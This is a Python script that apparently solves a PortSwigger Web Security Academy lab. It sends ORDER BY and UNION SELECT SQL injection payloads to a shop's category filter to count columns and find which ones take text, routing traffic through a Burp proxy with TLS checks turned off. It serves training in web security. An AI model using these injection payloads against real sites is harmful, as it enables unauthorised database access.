# python sql_injection_solution_8.py -t https://0a830046045d2a5b80487c75006700ed.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def find_column(self):
        i = 1
        while True:
            sqli_payload = f"Accessories' ORDER BY {i} --"
            url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
            url = self.url + f'/filter?category={url_encode_sqli_payload}'
            print(f"[-] DEBUG: {url}")
            res = self.session.get(url)
            if res.status_code == 500:
                num_column = i - 1
                return num_column
            i += 1

    def find_column_type_string(self):
        num_column = self.find_column()
        print(f"[*] Found {num_column} columns in query")

        string_columns = []

        for i in range(1, num_column + 1):
            # Tạo list NULL, thay vị trí thứ i bằng 'a'
            columns = ['NULL'] * num_column
            columns[i - 1] = "'a'"  # chú ý: cần quote cho string literal chuỗi
            sqli_payload = f"Accessories' UNION SELECT {', '.join(columns)} --"

            url_encode_sqli_payload = urllib.parse.quote(sqli_payload, safe='')
            url = self.url + f'/filter?category={url_encode_sqli_payload}'
            print(f"[-] DEBUG: {url}")

            res = self.session.get(url)

            # Nếu không có lỗi 500 và response chứa 'a' → cột này là string
            if res.status_code != 500:
                # Kiểm tra thêm: response có chứa 'a' không (tránh false positive)
                # Có thể dùng marker đặc biệt để chắc chắn hơn
                string_columns.append(i)
                print(f"[+] Column {i} is string-compatible")

        return string_columns

def main():
    parser = argparse.ArgumentParser(description="Lab: SQL injection UNION attack, finding a column containing text")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)

    results = exploit_bot.find_column_type_string()
    print(f"\n[*] Results exploit")
    print(results)

if __name__ == "__main__":
    main()
